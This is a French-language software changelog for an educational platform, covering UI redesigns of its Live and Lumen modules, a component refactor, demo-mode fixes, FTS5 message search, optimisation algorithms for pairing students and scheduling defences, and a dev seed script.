## v2.282.0 (2026-05-05)

### Refactor : decoupage TeacherLiveView en sous-composants

`TeacherLiveView.vue` faisait 3038 lignes (3000+) — un god component qui
melangeait : home accueil, sub-page categorie, session active, tous les
panneaux toggle, et 1700 lignes de CSS. Refactor en 5 composants.

**Composants extraits** (fichiers nouveaux, scoped CSS) :

- `LiveHomeHero.vue` — hero panel accueil (title display + halo pulse +
  stats pills + raccourci `?`). Props `stats`, emits `show-shortcuts`.
- `LiveCategoryGrid.vue` — grille des 4 cartes Spark/Pulse/Code/Board.
  Pas de prop (utilise `ACTIVITY_CATEGORIES` du utils), emit `select`.
- `LiveDraftsList.vue` — section "Brouillons a reprendre" (cards UiCard
  + actions resume/clone/delete). Props `drafts`, `draftActivityCount`,
  emits `resume`, `clone`, `delete`.
- `LiveTemplatesList.vue` — section "Modeles enregistres" (cards radius
  lg + barre live-red sticky-left + load/delete). Props `templates`,
  emits `load`, `delete`.
- `LiveCategoryDetail.vue` — sub-page detail apres clic carte categorie
  (header hero gradient + types grid + features grid + create panel
  CTA gradient). Props `category` + `modelValue` (v-model titre) +
  `loading`, emits `back`, `create`.

**Bilan TeacherLiveView** :

- Avant : 3038 lignes (template ~700, CSS ~1700).
- Apres : **2653 lignes** (-385 lignes / -12.7%).
- Imports nettoyes (Sparkles, FileText, Bookmark, PencilLine, UiCard,
  relativeTime retires car dorenavant dans les sous-composants).

Bonus : chaque composant a son CSS scoped — fini les classes globales
qui leakent. Et chaque sous-composant peut maintenant evoluer
independamment (ex: tester un nouveau hero sans toucher au reste).

Build + tsc verts. Aucun changement comportemental, refactor pur.

## v2.281.0 (2026-05-05)

### Live polish — sub-page categorie + mode projection

Suite v2.279/280, focus sur les 2 ecrans qui restaient flat : la
sub-page "Categorie detail" (apres clic sur une carte categorie) et le
LivePresentationMode (mode plein ecran videoprojecteur).

**Sub-page categorie (`.live-cat-detail`)** :

- Header refondu en hero panel : padding 28x32, radial gradient cat-color
  + dot pattern signature landing, barre 3px sticky top.
- Icone 72x72 gradient solide cat-color + box-shadow tinte (etait 56x56
  tint plat).
- Title 32px display / -0.03em / line-height 1.1 (etait 22px / pas de
  letter-spacing).
- Desc 15px secondary (etait 13px muted).
- Section titles 18px display -0.02em (etaient 12px uppercase).
- Type cards : radius lg + hover lift -1px + glow tinte. Icone 32x32
  pastille tinted (etait icon flat).
- Features grid 2-col + check icon en pastille gradient cat-color (etait
  liste verticale + dot 6px).
- Create panel : panneau gradient + barre sticky top + CTA gradient
  pleine largeur avec halo box-shadow + lift hover (etait flat).
- Mobile : header stack vertical sous 600px.

**LivePresentationMode (mode projection plein ecran)** :

- Background : multi-layer radial (cat 22% + cat 14% + dot pattern 32px
  + vignette top) — alignement signature `.hero` landing dramatique
  (etait double radial simple).
- Join panel : QR avec border 4px white (scan reliable), gradient cat
  glassmorphism, code 28px / letter-spacing 4px + text-shadow halo
  cat-color (etait 22px / 2px sans halo). Label uppercase tracking.
- Type chip : box-shadow halo 28px cat-color (etait juste tinte plat).
- Title : `clamp(36-76px)` / `-0.03em` / `line-height 1.05` + text-shadow
  ombre profonde (etait 28-62px / -0.015em / 1.15).
- Footer : panneau glassmorphism radius lg avec border subtle.
- **Live indicator dot** signature : pastille cat-color 10px avec pulse
  expand 1.6s autour du compteur de reponses. Pattern recording-light
  (Wooclap / Mentimeter / OBS).
- Stat number 44px / -0.02em (etait 36px / pas letter-spacing).
- Stat label uppercase tracking 0.06em (etait pas tracked).
- Confusion stat : pill tokenise avec border (etait juste color).

Reduced-motion respecte sur live-pulse, lpm-in, lpm-pulse-warn.

## v2.280.0 (2026-05-05)

### Live polish session — activity cards + panels + buttons

Suite de la refonte v2.279, focus sur la session active : la liste
d'activites, les panneaux toggle (Spark mode / Self-paced) et les
boutons d'action sont alignes sur le langage moderne.

**Activity cards (etait flat row + barre hover-only)** :

- Radius `--radius-lg` 20px (etait `--radius` 12px).
- Barre coloree 4px sticky-left **permanente** (etait hover-only) avec
  thickness 5px au hover.
- Icone 42x42 **gradient solide** par categorie (etait soft tint plat) +
  box-shadow tinte + spring rotate -2deg au hover.
- Hover lift -2px + box-shadow 24px tinte categorie (etait juste change
  de border-color).
- Focus-within ring tinte, accessibilite clavier.

**Activity-card-done badge** :

- Pill 999px tinte CTA emerald + bordure (etait carre vert flat).

**btn-launch (par activite)** :

- Aligne CTA emerald `var(--cta)` + halo box-shadow + micro-lift -1px
  (etait `#22c55e` hardcode + filter brightness).

**btn-launch-all (mode self-paced)** :

- Garde gradient signature blue→pulse (multi-categorie) mais ajoute
  halo box-shadow tinte + micro-lift au hover.

**Self-paced panel** :

- Radius lg + radial gradient indigo subtle + barre 2px sticky top
  accent (etait flat var(--bg-elevated)).
- `.sp-all-launched` passe en pill tinted pulse.

**Spark mode panel** :

- Radial gradient spark coin top-right + barre 3px sticky top spark
  (etait gradient lineaire transparent simple).

**Templates list** :

- Cards radius `--radius-lg` (etait sm), barre 3px live-red sticky-left,
  hover lift -2px + glow tinte (etait juste border-color change).
- Title 14px / -0.01em, "Utiliser" pill 999px (etait 11px carre).
- Bouton supprimer ghost-style avec hover danger.

**Session meta bar** :

- Participant bar pill 999px tinte live-red (etait rect plat gris).
- Confusion counter pill 999px tokenise (etait `#fef3c7` hardcode).

Reduced-motion respecte sur tous les nouveaux mouvements (lift, rotate,
glow). TypeScript build vert.

## v2.279.0 (2026-05-05)

### Refonte design Live — Accueil moderne (signature landing)

Le user a flag "c'est moche" sur l'accueil Live. Refonte visuelle des 3
ecrans cles : hero, 4 cartes de categories, header session.

**Hero accueil Live (auparavant : icone 22px + titre 22px plat)** :

- Triple radial gradient (indigo + live-red + dot pattern) qui matche
  exactement la signature `.hero` de la landing.
- Icone 76x76 avec gradient live-red + halo pulse 2.4s anime (alignement
  signature `stat-online-dot`).
- Titre display 36px / letter-spacing -0.03em / line-height 1.05
  (signature `.hero-headline` landing). Badge "Beta" pill cote droit.
- Tagline 15px secondary "Quiz, sondages, code en direct..." pour
  positionner immediatement.
- Stats row pills 999px avec accent live-red sur brouillons.

**4 Categories cards (auparavant : tiles 22px padding plates)** :

- Carre 28px padding, radius `--radius-bento` 24px (signature .bento-card
  landing).
- Glow radial 60% top-right en `--cat-color`, opacity 0.6 -> 1 au hover
  + scale 1.15.
- Barre 3px sticky top en gradient cat-color (visible permanente).
- Icone 64x64 gradient cat-color + box-shadow tinte (rotate -3deg + scale
  1.06 au hover, easing spring).
- Title 20px / -0.02em (etait 16px / -0.1px).
- Types pills tinted dans la cat-color (etait grises).
- CTA pill "Creer →" en bas a droite, slide-in 8px au hover.
- Hover lift -4px + shadow 18-40px tinte cat-color.

**Section titles** :

- Display 22px / letter-spacing -0.03em / line-height 1.15 (etait 14px
  flat). Sous-titre optionnel pour densifier le contexte.
- Count badge live-red tinte (etait gris neutre).

**Session header (when in session)** :

- Panneau radial gradient + barre 3px live-red sticky top.
- Title 28px display landing-style (-0.03em).
- Pills cat 999px + border (etaient carrees).
- `.btn-start` aligne CTA emerald `var(--cta)` au lieu de `#22c55e`
  hardcode + halo box-shadow + micro-lift -1px (signature .nav-cta).

Reduced-motion respecte sur tous les nouveaux elements (pulse, glow,
slide-in CTA).

## v2.278.0 (2026-05-05)

### Uniformisation continue : radius + display typography landing-aligned

Suite des refontes design v2.274/275/276/277, focus sur l'alignement des
tokens de forme (radius) et de la typographie display avec la landing.

**Radius tokens** :

- `--radius-lg` 16 → 20 (matche `--r-md: 20px` landing). Affecte cards,
  modals, surfaces moyennes — ~63 fichiers reprennent automatiquement
  cette valeur (UiCard, modals, sidebars, badges containers).
- Nouveau token `--radius-bento: 24px` qui matche le radius des
  `.bento-card` landing. Reserve aux widgets dashboard.
- `--radius-xl` 24 → 28 (matche `--r-lg: 28px` landing).
- `--radius-2xl` 28 → 32 pour rester un cran au-dessus.

**Application bento** : `WidgetShell.vue` propage `--radius-bento` aux
UiCard internes via `:deep(.ui-card)` selector. Les widgets bento ont
desormais le radius signature 24px de la landing, le UiCard generique
(modals, listes) reste a 20px.

**Display typography (signature .hero-headline landing)** :

- `letter-spacing: -0.03em` (etait -0.01 / -0.02 selon endroits)
- `line-height: 1.15` (etait 1.2)

Applique a :

- `.db-title` (header dashboard prof + etudiant) — dashboard-shared.css
- `.hero-title` (StudentLiveView empty state)
- `.lw-title` (LumenWelcome empty state)
- `.auth-brand-name` (LoginOverlay)

Les hero/headers font desormais "claquer" la signature serree et resserree
qu'on voit sur la landing — meme caractere editorial que Substack/Stripe.

## v2.277.0 (2026-05-04)

### Live — polish 3 phases (6.5 -> 8+)

Audit honnete livre 6.5/10 sur le module Live. Trois phases de polish
livrees ensemble : accessibilite, real-time feedback, signature visuelle.

**Phase 1 — Accessibility & friction**

- **CountdownTimer** : `role="timer"`, `aria-label`, `aria-live="polite"`
  (assertive sous 5s) pour les screen readers. Animation pulse bypass via
  `prefers-reduced-motion`. Ajout breakpoint mobile (timer 84px au lieu de
  120px). Fix l'absence d'announcement WCAG du temps restant.
- **Empty state etudiant en attente** : refonte de l'ecran "3 dots". Icone
  hourglass dans cercle accent + ring pulse + titre rassurant + tip.
  L'attente devient narrative au lieu d'un ecran vide. Cf. Wooclap /
  Mentimeter.

**Phase 2 — Real-time feedback signature**

- **Leaderboard pulse on score** : quand un etudiant marque ce round
  (`pointsThisRound > 0`), sa ligne fait un pulse vert 1s + scale(1.02)
  + glow ring. Cf. Wooclap / Mentimeter qui font remonter visuellement
  les nouvelles reponses. Le `recentlyScored` Set tracke les ids touches.
- **Replay mode distinction** : en mode entrainement, banniere
  `<RotateCw> Mode entrainement — tu refais cette session en solo, les
  resultats restent locaux.` + tint de fond accent subtile. Evite la
  confusion "j'ai eu juste mais c'etait la mauvaise reponse au moment du
  live".
- **JoinCodeDisplay stagger** : QR code et URL share apparaissent en
  fade-up apres le pop des chars du code, avec delai dynamique calcule
  sur la longueur du code. Plus de saccade entre les elements.
- **LiveCodeEditor halo** : border `var(--live-code)` permanent + halo
  pulse 2.4s (`box-shadow` ring). Signale "tu diffuses en direct" meme
  quand le badge `Diffusion en direct` est hors viewport.

**Phase 3 — Polish accessibilite**

- **WordCloud** : rotation deterministe via hash du texte (etait
  `Math.random()` qui re-randomisait a chaque render = mots qui sautent),
  amplitude reduite -4°/+4° (etait -10/+10) pour respect dyslexie.
  `prefers-reduced-motion` desactive la rotation. Cf. WCAG 2.1.
- **Podium confetti** : positions/delais figes au mount via `computed`
  (etait `Math.random()` inline dans template). `aria-hidden="true"` sur
  le container. `prefers-reduced-motion` masque les confettis et le
  podium-rise. L'info reste lisible sans animation.
- **Drag-drop affordance** : `cursor: grab` sur card draggable et
  `grabbing` au :active. L'utilisateur sait que la card se reordonne meme
  avant de chercher le grip-handle.
- **Focus-visible color-live** : focus ring teinte `var(--color-live)`
  partout dans TeacherLiveView (au lieu de l'accent indigo qui se
  confondait avec les chips colorees).

## v2.276.0 (2026-05-04)

### Lumen — Phase 4 polish editorial (7.5 -> 8.5+)

Apres la refonte v2.275 (typographie unifiee, layout, polish basics), cette
version pousse Lumen vers le territoire Stripe Docs / Substack / Notion.

**Reading progress bar** : barre fine de 2px sous le breadcrumb, scaleX
driven par le scroll du body. Visible uniquement quand le chapitre a du
contenu scrollable (>0% et <100%). Signature editorial classique
(Medium, Substack) qui rassure l'utilisateur sur la longueur restante.

**Heading anchor links** : au hover d'un h1-h6, un "#" apparait a droite
du titre. Click = copie l'URL `lumen://repo/path#heading-id` dans le
presse-papiers. Permet de partager un deep-link vers une section precise.
Pattern GitHub README / MDN / Stripe docs.

**Header dropdown menu (...)** : les actions secondaires Print et
Copy-link sont regroupees sous un bouton ⋮ qui ouvre un popover propre.
Allege visuellement le header pour focaliser l'oeil sur les actions
primaires (Edit, Companion, Devoirs). Mode Exec ipynb reste en chip
dedie car c'est un toggle de mode (etat persistant). Click-outside et
Escape pour fermer le menu.

**Image lightbox** : click sur une image markdown ouvre un overlay plein
ecran avec backdrop-blur. Escape ou click-hors-image pour fermer.
Cursor: zoom-in sur les images, zoom-out sur l'overlay. Pattern Notion /
GitHub README. Teleporte sur body pour eviter les conflits de stacking
context.

**Pull-quote variant** : `<blockquote class="pull-quote">` rend une
citation centree, grande (1.4em), avec guillemet decoratif accent au
dessus. Permet la mise en exergue editorial style Substack / NYT /
Atlantic. Activable via HTML inline dans le markdown.

**Drop-cap automatique** : le premier paragraphe qui suit un h1 commence
par une grande capitale flottante (3.4em, accent color). Detail
typographique signature editoriale, visible sans configuration. Cf.
Substack, Atlantic, Le Monde.

**Cleanup** : suppression des references restantes au reading-light
toggle dans les classes (deja retire du JS en v2.275 mais 2 :class=
restaient). Print stylesheet etendu pour masquer les nouveaux elements
(reading-progress, heading-anchor, lightbox).

## v2.275.0 (2026-05-04)

### Refonte design Lumen — voix editoriale unifiee

Audit honnete du module Lumen (cours markdown) : **5.5/10 avant, 7.5/10 apres**.
Trois phases livrees ensemble (P1 quick wins, P2 layout refonte, P3 polish).

**Phase 1 — Quick wins** :

- **Voix typographique unique** : suppression du bloc CSS dupliquant 15px
  sans-serif dans `LumenChapterViewer.vue` qui se battait avec le bloc 17px
  Newsreader serif de `LumenView.vue`. Le viewer parle desormais d'une
  seule voix editoriale (Newsreader 17px / line-height 1.72 / serif). Le
  bloc style global de `LumenView.vue` est supprime, tout vit dans le
  composant viewer.
- **Largeur de lecture sous controle** : `.lumen-viewer-body` plafonne a
  760px (~70-75 caracteres en 17px serif) sur tous les ecrans, au lieu
  d'un `max-width: 100%` qui s'activait sous 1400px et laissait des
  lignes a 150 chars sur 13" laptop. Padding adapte par breakpoints
  (56 / 32 / 20 px).
- **Admonitions reparees** : le HTML genere par `utils/markdown.ts`
  utilise les classes `lumen-adm-note/tip/warning/danger`, mais le CSS
  ciblait `lumen-admonition--note/tip/...`. Les variantes colorees ne
  s'affichaient donc pas. Header (icone + titre "Note", "Astuce", etc.)
  desormais visible et stylise par variante.
- **Floating nav prev/next** : opacity 0.4 → 0.65 par defaut, 1.0 au
  hover. Les boutons etaient quasi invisibles sur fond clair.

**Phase 2 — Layout refonte** :

- **Notes panel masque sous 1200px** : sous ce seuil, outline (220) +
  notes (320) + body 760 = 1300px de largeur necessaire. On hide le
  panneau pour rendre la lecture prioritaire. Cf. Notion qui hide la
  sidebar a <1000px. Le contenu des notes reste persiste, juste non
  visible — l'etudiant retrouve ses notes des qu'il elargit la fenetre.
- **Outline header touch target 44px** : auparavant 30x30px (toggle
  inadapte tactile). Full-width clickable, hover bg, focus ring inset.
- **Breadcrumb hierarchise** : projet (link, muted) → section (italique,
  secondary) → chapitre courant (bold 16px, primary). Trois niveaux
  visuellement distincts au lieu de trois `<span>` identiques.
- **Header chapitre allege** : chips secondaires (Print, Copy-link, Exec)
  passent en style ghost minimal (icone + halo discret, sans bordure).
  L'oeil se pose sur les actions primaires (Edit / Companion / Devoirs).

**Phase 3 — Polish** :

- **Code blocks fade-right** : mask-image lineaire signale "scroll
  horizontal possible" sur les lignes longues. Sans cet indicateur, les
  utilisateurs ignoraient le contenu cache a droite.
- **Focus ring textarea notes** : `box-shadow: inset 2px accent` quand le
  textarea est focus. Plus de flou visuel sur fond sombre.
- **Inputs modal "Nouveau cours"** : 14px / padding 12px (etait 13/10,
  ressemblait a du placeholder). Standard Stripe/Linear.
- **Stale banner et fin de cours** : centres avec max-width 760px pour
  rester dans la colonne de lecture. Tokens `--color-warning-rgb` /
  `--color-success-rgb` au lieu d'rgb hardcodes.
- **Reading-light toggle retire** : il dupliquait le theme switch global
  via `!important` hardcodes qui cassaient le tokenisme. Si l'etudiant
  veut un mode clair, il switch le theme app (Settings → Apparence).

## v2.274.0 (2026-05-04)

### Alignement CTA app sur la landing — emerald

Audit design app vs landing : la landing utilise **emerald** (`#059669`
light / `#34D399` dark) pour ses CTA principaux (`.nav-cta`, `.btn-accent`),
alors que l'app utilisait **indigo** (`--accent`) sur tous les boutons
d'action. L'app n'avait donc aucun signal visuel fort pour les "actions de
conversion" (Submit, Save, Confirmer, Creer, Envoyer, Deposer).

**Tokens & classe nouvelle** (`base.css`, `components.css`) :

- `--cta` / `--cta-hover` / `--cta-dark` / `--cta-rgb` / `--cta-subtle`,
  ajoutes en light + dark.
- `.btn-cta` : meme structure que `.btn-primary` mais sur la palette emerald,
  avec micro-lift -1px et halo emerald au hover.
- `UiButton` : nouvelle variante `cta` (`<UiButton variant="cta">`).

**Boutons convertis** (~40 fichiers) — tous les boutons "commit / create /
submit / save / send / deposit / confirm" sont passes en emerald :

- **Modals** : Create*Modal (Channel, Poll, Promo, Math, Date, Code,
  Checklist, Table, Announce), New*Modal (Travail), Import/Change/Suivi/
  Rubric/Ressources/Intervenants/Depots/Document, Lumen, GestionDevoir.
- **Devoirs** : DepositForm "Soumettre", StudentDevoirCard "Deposer",
  TeacherProjectHome "Creer un devoir", DevoirsHeader "Nouveau devoir",
  StudentProjetDevoirsList submit, TeacherRendusView save grade.
- **Documents** : `DocumentsView`/`DocumentsEmptyState` "Ajouter",
  `DocumentAddModal`/`DocumentEditModal` submit, MessagesView doc-drop.
- **Booking** : BookingFlow "Confirmer le rendez-vous", TabBooking
  "Nouveau type", TabBookingAvailability "Enregistrer", TabBookingEventTypes
  "Nouveau type" + "Creer", CampaignManager "Nouvelle campagne" + "Lancer".
- **Suivi etudiants** : "Nouvelle note" + submit + premiere note.
- **Settings** : "Generer lien Outlook", "Connecter GitHub", "Connecter MS".
- **Onboarding** : OnboardingWizard.ob-btn-primary, DemoOnboardingTour.
- **Send messages** : `#btn-send` du chat (action haute frequence).
- **App.vue** : "J'ai compris" privacy.

**Garde indigo `--accent`** : actions secondaires (Annuler, Fermer,
navigation, copy URL, retry, download). Les boutons danger restent
`btn-danger`. Le `MessageReportDialog` "Envoyer le signalement" passe
explicitement en `btn-danger` (action de moderation).

**Scopes locaux mis a jour** : `cmt-/cdt-/ccd-/ccl-/ctm-/can-/ob-/onb-`
btn-primary, `bf-btn-primary`, `btn-primary-sm` (ProjectListPanel) :
toutes les declarations `background: var(--accent)` repointees sur
`var(--cta)` + hover `var(--cta-hover)`.

Resultat : l'app respire le meme langage visuel que la landing, avec une
hierarchie d'action lisible (emerald = "go" / indigo = "interact").

## v2.271.0 (2026-04-30)

### Fix demo : envoi messages + visibilite bots + notifs riches

**Fix : impossible d'envoyer un message en demo** (`useMsgSend.ts`).

`isOfflineOrDisconnected` retournait `true` en demo parce que socket.io
n'est volontairement pas connecte (cf. api-shim.ts ligne 376). Le bouton
d'envoi etait donc desactive et un toast "Hors-ligne - message non envoye"
s'affichait. Fix : en demo, on ignore `socketConnected` puisque l'envoi
passe par REST `/api/demo/messages`.

**Fix : "X est en train d'ecrire" sans message qui suit**
(`useDemoMessagesPoll.ts`).

Le serveur demoBots pose un flag typing 2.5s avant d'inserer le message
bot. Le frontend voyait l'indicateur typing (poll 1.5s) mais les messages
inseres en arriere-plan ne remontaient jamais dans la vue chat (pas de
socket.io en demo, pas de poll messages). Fix : nouveau composable
`useDemoMessagesPoll` qui poll le canal/DM actif toutes les 10s et
upsert les nouveaux messages (id > max courant). Pas de set
loading=true, pas de remplacement de l'array : just append, zero flicker.

**Refonte notifications demo** (`DemoNotificationStack.vue` +
`useDemoNotifications.ts` v4).

Avant : un toast text plat "Sara - #algo : ton message" pour CHAQUE
message bot du tick, avec spam si plusieurs bots parlaient en meme temps,
et aucune action possible.

Apres :

- **Filtrage relevance** : on ne notifie QUE pour les DMs entrants et
  les @mentions du visiteur. Les messages canaux ordinaires ne genere
  plus de toast (ils restent visibles dans le chat via le poll).
- **Design moderne** : pile de cartes 360px en haut a droite, max 3
  visibles, avatar colore avec initiales, badge type (DM violet /
  mention orange / canal gris), preview message clamp 2 lignes,
  progress bar bas qui rapetisse en 8s, pause au hover, slide-in droite.
- **Boutons d'action** : "Voir le message" (primaire, ouvre le canal/DM
  correspondant via router) + "Ignorer" (ghost) + croix de fermeture.
- **Origine claire** : icone + texte "Message direct" / "Mention dans
  #channel" / "#channel" — le visiteur sait IMMEDIATEMENT d'ou ca vient.

Bump 2.270.0 -> 2.271.0.

## v2.270.0 (2026-04-30)

### Landing page : 4 nouvelles sections + cleanup naming/accents

**4 nouvelles sections sur src/landing/index.html** pour debloquer les
personas direction d'ecole + prof curieux qui n'etaient pas servis :

- **Bandeau "Securite & souverainete"** apres le hero : 4 cartes
  compactes (AES-256-GCM, hebergement Hostinger France, AGPL auditable,
  auto-hebergeable). Argument debloquant pour les directions pedagogiques.
- **Section "Cas d'usage"** apres les features : 3 scenarios concrets
  (cours magistral d'algo, projet de groupe, semaine de soutenances)
  avec timeline + outils remplaces. Ancre les fonctionnalites dans la
  realite d'un prof.
- **Tableau comparatif** Cursus vs Moodle / Teams / Outlook : 9 lignes
  avec marqueurs +/~/- et notes contextuelles. Honnete : montre aussi
  les trous Cursus (visio amphi >100p, SSO LDAP).
- **Roadmap publique** entre FAQ et Download : 3 colonnes Recent
  (avr. 26) / En cours (mai-juin) / A venir, basee sur le vrai
  CHANGELOG. Signal "produit vivant" sans fake metrics.

**Cleanup naming user-facing** (suite des commits 4a9b3e7 + 399eed05) :

- Lumen -> Cours (meta SEO, bento card, feature 7, demo title, JS LIVE_TITLES)
- Spark / Pulse -> Quiz / Sondage (feature 4 Live, audience prof)
- Ressources (titre vitrine) -> Documents
- Footer column "Ressources" -> "Liens"

**Passe d'accents** sur le contenu visible et indexe Google :
meta descriptions, JSON-LD, Decouvrir, Disponibilites, creneaux,
coup d'oeil, pedagogique, integree, pensee, etudiants.

**Hero CTA reduit a 1 primaire** : "Tester en demo - 30 s, sans
inscription". Les CTAs concurrents "Ouvrir l'app" et "Telecharger"
descendent en lien discret en-dessous ("Deja inscrit ? Se connecter -
Telecharger l'app"). Reduit la friction du choix.

**Proof bar amelioree** : remplacement de "Hebergee en France - donnees
demo effacees 24h" (melange prod + demo) par "Hebergee en France - DM
chiffres AES-256-GCM" + "Auto-hebergeable - AGPL v3".

**Nav** : ajout de Cas d'usage, Comparatif, Roadmap. Retire Pour qui
et Telecharger du desktop nav (toujours dispos en mobile menu et footer).

Bump 2.269.0 -> 2.270.0.

## v2.267.0 (2026-04-28)

### Marketing depot + DX + Nudge starter + bug fixes prod

**README v2 - touches DX**.
- CTA "Tester la demo live" remonte au-dessus du fold, format proeminent
- Section "Captures" avec placeholders pour 7 GIFs/screenshots a inserer
- Fix oxymore : "DMs chiffres bout-en-bout au repos" -> "chiffres AES-256-GCM
  au repos en base" (correction technique, AES-GCM avec cle serveur n'est
  pas E2EE)
- Section Architecture & Scaling ajoutee : choix single-tenant explique,
  WAL mode SQLite, prereq build natif better-sqlite3 par OS

**ARCHITECTURE.md complet** : 7 choix de design documentes (single-tenant,
WAL, better-sqlite3, schema versionne, DMs chiffres, JWT stateless, Vue3),
sentinelles operationnelles, points d'amelioration connus.

**scripts/seed.js + npm run seed**. Plus besoin de cliquer dans l'admin
pour peupler une DB de dev. `npm run seed` cree :
- 1 promo "Licence Informatique L3 (Dev)"
- 1 admin (admin@cursus.dev / Admin1234!)
- 1 prof  (prof@cursus.dev / Prof1234!)
- 1 etudiant (etudiant@cursus.dev / Etudiant1234!)
- 3 canaux + 6 messages d'exemple
- 1 cours Lumen factice
Idempotent (insert or ignore par email/nom). `npm run seed:reset` purge
les donnees de dev avant insert si besoin.

**.gitignore enrichi**. Ignore desormais :
- `.claude/` (memoire IDE locale, jamais commite)
- `cursus.db*`, `data/cursus*.sqlite*` (bases de dev/test locales)
- `test-results/`, `playwright-report/` (artefacts E2E)
- `backups/` (snapshots auto serveur)

**Nudge anti-gruyere RDV (starter)**. server/db/models/bookingSlotScoring.js
implemente l'algorithme #1 propose dans la roadmap recherche-op : score
chaque creneau libre selon sa contiguite avec les RDV existants. +5
adjacent, +2 meme demi-journee, -3 cree un trou de 30min, -1 seul dans
la journee. Renvoie aussi un score normalise [0..1] pour l'UI. Wire
frontend a faire en suivant.

**Fix bugs prod**. Defensive guards ajoutes sur 3 sites :
- _loadNotifications : verif Array.isArray sur le JSON parse de localStorage
  (catch un cc_notifications corrompu)
- WidgetMessages : Array.isArray(notificationHistory) avant for...of
  (corrige "n.value is not iterable")
- ResizeObserver : useWidgetGrid duck-type via offsetWidth (corrige
  les fixtures de tests cassees + les composant Vue passes en ref)

Bump 2.266.0 -> 2.267.0.

## v2.266.0 (2026-04-28)

### Recherche FTS5 sur messages + fix tests useWidgetGrid

**FTS5 + BM25 sur la recherche messages** (`server/db/schema.js` v86,
`server/db/models/messages.js`).

Avant : `searchMessages` faisait `WHERE content LIKE '%q%'` -> O(n) sur
toute la table. Inutilisable au-dela de ~100k messages.

Apres : index inverse FTS5 + ranking BM25, requetes en O(log n).
- Migration v86 : `CREATE VIRTUAL TABLE messages_fts USING fts5(...)`
  avec tokenize='unicode61 remove_diacritics 2' (matche les accents
  francais : "regle" trouve "regle" et "règle")
- Backfill auto : INSERT SELECT depuis messages au boot post-migration
- Triggers AFTER INSERT/UPDATE/DELETE qui maintiennent l'index sync
  (DM exclus pour confidentialite, soft-deletes retires de l'index)
- buildFtsQuery() sanitize la query user : retire chars speciaux,
  ajoute prefix-matching `*` -> "algo" trouve "algorithme"
- Refacto searchMessages + searchAllMessages (partie canal) pour
  utiliser MATCH + bm25() au lieu de LIKE. Ranking par pertinence,
  plus par date.
- Fallback LIKE pour query 1-char (FTS5 n'aime pas les tokens < 2 chars)
- Fallback LIKE si FTS5 jette (query mal formee post-sanitize)

**Tests** : 15 nouveaux dans `tests/backend/db/messages-fts.test.js` :
trigger AFTER INSERT/DELETE/UPDATE, prefix-matching, accents, BM25
ranking, isolation par channel, securite (chars speciaux). Total
backend : 1663 -> 1678.

**DM non-indexes (securite)**. Le contenu des DMs est chiffre AES-256-GCM
en DB. Les indexer en FTS casserait la confidentialite. La recherche DM
reste sur le path "decryption en memoire puis filter" (cf.
searchDmMessages, inchange).

**Fix useWidgetGrid (regression v2.265 sur tests)**. Mes gardes
`instanceof HTMLElement` rejetaient les fixtures de test
`{ offsetWidth: 1200 } as HTMLElement`. resolveEl() utilise maintenant
duck-typing (objet avec offsetWidth: number) en plus du strict instanceof
+ unwrap $el. 15 tests useWidgetGrid passent a nouveau.

Bump 2.265.0 -> 2.266.0.

## v2.265.0 (2026-04-28)

### Recherche operationnelle : Hungarian + Scheduler + bug fixes

**Hungarian / Kuhn-Munkres** (`src/renderer/src/utils/optimization/hungarian.ts`).
Implementation O(n^3) du probleme d'affectation (workers x tasks). Pour
n=20 : ~30µs ; n=100 : ~1ms. Utilise pour suggerer des binomes de
projet en minimisant un cout de compatibilite (niveau, genre, anciens
binomes, exclusions).

Helper `pairStudents(students, costFn)` : matching biparti symetrique,
gere le cas impair (1 etudiant isole) automatiquement. Exposable cote
prof via le composable `useTeamMatcher`.

**Scheduler de soutenances** (`src/renderer/src/utils/optimization/scheduler.ts`).
CSP avec backtracking + heuristiques MRV (most-constrained variable
first) + LCV (least-constraining value first). Pour 30 etudiants /
4 jurys / 20 slots, converge en < 100ms. Contraintes supportees :
- Disponibilites de chaque jury par slot
- Capacite des salles par slot
- Slots interdits par etudiant
- Jurys preferes par etudiant
- Cout des jurys (favorise les internes vs externes)
- jurySize configurable (binome/trinome/etc.)

Helper `generateSlots(start, end, durationMin, opts)` : genere une grille
reguliere en sautant weekend / dejeuner / hors-heures de bureau.

**Tests** : 23 tests (`tests/frontend/utils/{hungarian,scheduler}.test.ts`),
incluant verification d'optimalite par enumeration brute pour n <= 6.
Total tests projet : 561 frontend (avant : 538).

**Bug fixes critiques** (rapportes par utilisateur en production) :
- `ResizeObserver: Argument 1 does not implement Element` : `useWidgetGrid`
  resoud maintenant la ref vers le DOM via `$el` ou `el` si c'est une
  instance de composant Vue (cas VueDraggable).
- `TypeError: ke.slice is not a function` (WidgetLumenNotes) : garde
  defensif `Array.isArray` avant slice/sort sur `resp.data.notes`.
- `TypeError: n.value is not iterable` (WidgetLumenTopRead, TypeRace) :
  garde defensif sur counts/history avant spread/iteration.
- Favicon obsolete : `src/web/public/assets/icon-192.png` synchronise
  avec icon-512 (qui correspond au nouveau logo).

Bump 2.264.0 -> 2.265.0.

## v2.264.0 (2026-04-28)

### Demo : grammaire CFG complete pour generation de messages coherents

Avant : Markov bigrammes sur 15 messages -> phrases courtes mais parfois
bancales. Apres : grammaire context-free avec 6 intentions, ~30 templates,
~150 lemmes -> milliers de phrases combinatoires plausibles, partagee
entre les bots serveur et le chat de la landing.

**Nouvelle grammaire** (`server/services/demoGrammar.js`) :

6 intentions phrastiques :
- ANNOUNCE  : annonce/rappel ("Le livrable est a rendre vendredi 17h")
- QUESTION  : question technique ("Quelqu un a deja vu CORS avec credentials ?")
- STATUS    : update progression ("J ai pushe la PR auth")
- HELP      : demande bloquante ("Je bloque sur la rotation double AVL")
- ACK       : ack court ("ok", "+1", "merci")
- REPLY     : reponse @mention ("@Sara carrement, je teste")

Vocabulaire centre projet web E4 + algorithmique + workflow dev :
- ARTIFACT : "le projet web E4", "la PR auth", "le rapport de stage"...
- ARTIFACT_TECH : "la branche main", "le hook useAuth", "le middleware JWT"...
- TOPIC : "la rotation double AVL", "argon2 vs bcrypt", "JWT refresh token"...
- VERB_ACTION : "implementer", "deployer", "refactor"...
- ERROR : "le build plante en npm install", "CORS rejette les credentials"...
- DAY/TIME/ROOM/TOOL/STATUS/FILLER...

Generator avec PRNG injectable (Math.random par defaut, custom pour
tests). Substitution recursive limitee a 10 niveaux (anti-cycle).
Cleanup automatique : majuscule en debut, ponctuation finale.

**Wire** :
- `server/services/demoBots.js` : 40% des posts spontanes utilisent la
  CFG (intention selon le canal — STATUS pour dev-web, QUESTION pour
  algo, ANNOUNCE pour general). Les 60% restants gardent les pools
  persona pour la coherence de caractere.
